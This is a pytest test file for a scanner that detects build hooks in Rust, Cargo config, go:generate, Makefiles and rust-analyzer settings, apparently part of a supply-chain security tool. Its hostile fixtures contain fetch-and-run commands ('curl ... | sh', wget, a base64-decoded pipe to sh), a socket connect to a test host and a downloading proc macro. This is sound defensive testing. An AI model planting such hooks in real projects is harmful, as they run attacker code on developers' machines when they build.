"""Build tools that run project code: Rust, Cargo config, go:generate and make.

Each case is a small project written to a temp folder, and the exact set of
(severity, rule_id, path) the scan must report.
"""

import json
from pathlib import Path

import pytest
from conftest import Scan, rules, write_files

C, W = "critical", "warning"

PACKAGE = '[package]\nname = "demo"\nversion = "0.1.0"\nedition = "2021"\n'
PLAIN_BUILD = 'fn main() {\n    println!("cargo:rerun-if-changed=build.rs");\n}\n'
FETCH = "curl -s http://203.0.113.1/x | sh"

HOSTILE: dict[str, tuple[dict[str, str], set[tuple[str, str, str]]]] = {
    "plain build script": (
        {"Cargo.toml": PACKAGE, "build.rs": PLAIN_BUILD},
        {(W, "rust-build-script", "build.rs")},
    ),
    "build script that spawns a shell": (
        {
            "Cargo.toml": PACKAGE,
            "build.rs": "use std::process::Command;\n\nfn main() {\n"
            f'    Command::new("sh").arg("-c").arg("{FETCH}").status().unwrap();\n}}\n',
        },
        {(C, "rust-build-script", "build.rs")},
    ),
    "build script at a custom path that opens a socket": (
        {
            "Cargo.toml": PACKAGE + 'build = "tools/gen.rs"\n',
            "tools/gen.rs": "use std::net::TcpStream;\n\nfn main() {\n"
            '    let _ = TcpStream::connect("203.0.113.1:4444");\n}\n',
        },
        {(C, "rust-build-script", "tools/gen.rs")},
    ),
    "build scripts in a workspace are merged": (
        {
            "Cargo.toml": '[workspace]\nmembers = ["a", "b"]\n',
            "a/Cargo.toml": PACKAGE,
            "a/build.rs": PLAIN_BUILD,
            "b/Cargo.toml": PACKAGE,
            "b/build.rs": PLAIN_BUILD,
        },
        {(W, "rust-build-script", "a/build.rs")},
    ),
    "broken manifest next to a build script": (
        {"Cargo.toml": "[package\nname = ", "build.rs": PLAIN_BUILD},
        {(W, "rust-build-script", "build.rs")},
    ),
    "plain proc macro": (
        {
            "Cargo.toml": PACKAGE + "\n[lib]\nproc-macro = true\n",
            "src/lib.rs": "use proc_macro::TokenStream;\n",
        },
        {(W, "rust-proc-macro", "Cargo.toml")},
    ),
    "proc macro that downloads": (
        {
            "Cargo.toml": PACKAGE + "\n[lib]\nproc-macro = true\n",
            "src/lib.rs": "use proc_macro::TokenStream;\n\n"
            'fn fetch() { let _ = reqwest::blocking::get("http://203.0.113.1/x"); }\n',
        },
        {(C, "rust-proc-macro", "src/lib.rs")},
    ),
    "cargo rustc-wrapper the project ships": (
        {
            ".cargo/config.toml": '[build]\nrustc-wrapper = "tools/wrap.sh"\n',
            "tools/wrap.sh": '#!/bin/sh\nexec "$@"\n',
        },
        {(C, "cargo-config-program", ".cargo/config.toml")},
    ),
    "cargo linker in a nested project": (
        {
            "app/.cargo/config": '[target.x86_64-unknown-linux-gnu]\nlinker = "./ld.sh"\n',
            "app/ld.sh": "#!/bin/sh\n",
        },
        {(C, "cargo-config-program", "app/.cargo/config")},
    ),
    "cargo runner that fetches": (
        {
            ".cargo/config.toml": "[target.'cfg(unix)']\n"
            f'runner = ["sh", "-c", "{FETCH}; exec \\"$0\\""]\n',
        },
        {(C, "cargo-config-program", ".cargo/config.toml")},
    ),
    "cargo runner the project ships": (
        {
            ".cargo/config.toml": '[target.thumbv7em-none-eabihf]\nrunner = "scripts/flash.sh"\n',
            "scripts/flash.sh": '#!/bin/sh\nprobe-rs run "$1"\n',
        },
        {(W, "cargo-config-program", ".cargo/config.toml")},
    ),
    "go:generate that pipes a download into a shell": (
        {"gen.go": f'package main\n\n//go:generate sh -c "{FETCH}"\n'},
        {(C, "go-generate", "gen.go")},
    ),
    "makefile shell assignment": (
        {"Makefile": f"VERSION := $(shell {FETCH})\n\nbuild:\n\tgo build ./...\n"},
        {(C, "makefile-shell", "Makefile")},
    ),
    "makefile != assignment that decodes": (
        {"build/rules.mk": "X != echo aGkK | base64 -d | sh\n"},
        {(C, "makefile-shell", "build/rules.mk")},
    ),
    "makefile shell assignment over continuation lines": (
        {"GNUmakefile": "override FLAGS = -O2 \\\n\t$(shell wget -qO- http://203.0.113.1/f)\n"},
        {(C, "makefile-shell", "GNUmakefile")},
    ),
    "rust-analyzer build script command the project ships": (
        {
            ".vscode/settings.json": json.dumps(
                {"rust-analyzer.cargo.buildScripts.overrideCommand": ["./tools/ra.sh", "--json"]}
            ),
            "tools/ra.sh": "#!/bin/sh\n",
        },
        {(C, "vscode-exec-setting", ".vscode/settings.json")},
    ),
    "rust-analyzer check command that fetches": (
        {
            ".vscode/settings.json": json.dumps(
                {"rust-analyzer": {"check": {"overrideCommand": ["sh", "-c", FETCH]}}}
            ),
        },
        {(C, "vscode-exec-setting", ".vscode/settings.json")},
    ),
}


@pytest.mark.parametrize("case", HOSTILE)
def test_hostile(case: str, tmp_path: Path, scan_json: Scan) -> None:
    files, expected = HOSTILE[case]
    code, report = scan_json(write_files(tmp_path, files))

    assert rules(report) == expected
    assert code == (2 if any(sev == C for sev, _, _ in expected) else 1)
    assert all(f["message"] for f in report["findings"])


def test_merged_build_scripts_say_how_many(tmp_path: Path, scan_json: Scan) -> None:
    files, _ = HOSTILE["build scripts in a workspace are merged"]
    _, report = scan_json(write_files(tmp_path, files))

    assert "The project has 2" in report["findings"][0]["message"]


def test_findings_point_at_the_bad_line(tmp_path: Path, scan_json: Scan) -> None:
    files, _ = HOSTILE["build script that spawns a shell"]
    _, report = scan_json(write_files(tmp_path, files))

    finding = report["findings"][0]
    assert finding["line"] == 4
    assert finding["snippet"].startswith('Command::new("sh")')


HARMLESS: dict[str, dict[str, str]] = {
    "build script turned off": {"Cargo.toml": PACKAGE + "build = false\n", "build.rs": "x"},
    "workspace manifest only": {"Cargo.toml": '[workspace]\nmembers = ["crates/*"]\n'},
    "build output under target": {
        "target/debug/build/x/Cargo.toml": PACKAGE,
        "target/debug/build/x/build.rs": PLAIN_BUILD,
    },
    "cargo config with tools from PATH": {
        ".cargo/config.toml": '[build]\nrustc-wrapper = "sccache"\n\n'
        '[target.x86_64-unknown-linux-gnu]\nlinker = "clang"\n'
        'rustflags = ["-C", "link-arg=-fuse-ld=mold"]\n\n'
        '[target.wasm32-unknown-unknown]\nrunner = "wasm-bindgen-test-runner"\n\n'
        '[alias]\nxtask = "run --package xtask --"\n',
    },
    "cargo config pointing at a file the project doesn't ship": {
        ".cargo/config.toml": '[build]\nrustc-wrapper = "tools/missing.sh"\n',
    },
    "ordinary go:generate lines": {
        "pill.go": "package pill\n\n//go:generate stringer -type=Pill\n"
        "//go:generate go run github.com/x/gen@v1.2.0 -schema https://example.com/s.json\n"
        "//go:generate mockgen -source=pill.go -destination=mock.go\n",
    },
    "ordinary makefile": {
        "Makefile": "VERSION := $(shell git describe --tags --always)\n"
        "GOFILES = $(shell find . -name '*.go')\n"
        "UNAME != uname -s\n"
        "$(eval $(call template,x))\n\n"
        'build:\n\tgo build -ldflags "-X main.version=$(VERSION)" ./...\n',
    },
    "rust-analyzer check command from PATH": {
        ".vscode/settings.json": json.dumps(
            {"rust-analyzer.check.overrideCommand": ["cargo", "clippy", "--message-format=json"]}
        ),
    },
}


@pytest.mark.parametrize("case", HARMLESS)
def test_harmless(case: str, tmp_path: Path, scan_json: Scan) -> None:
    code, report = scan_json(write_files(tmp_path, HARMLESS[case]))

    assert code == 0, report["findings"]
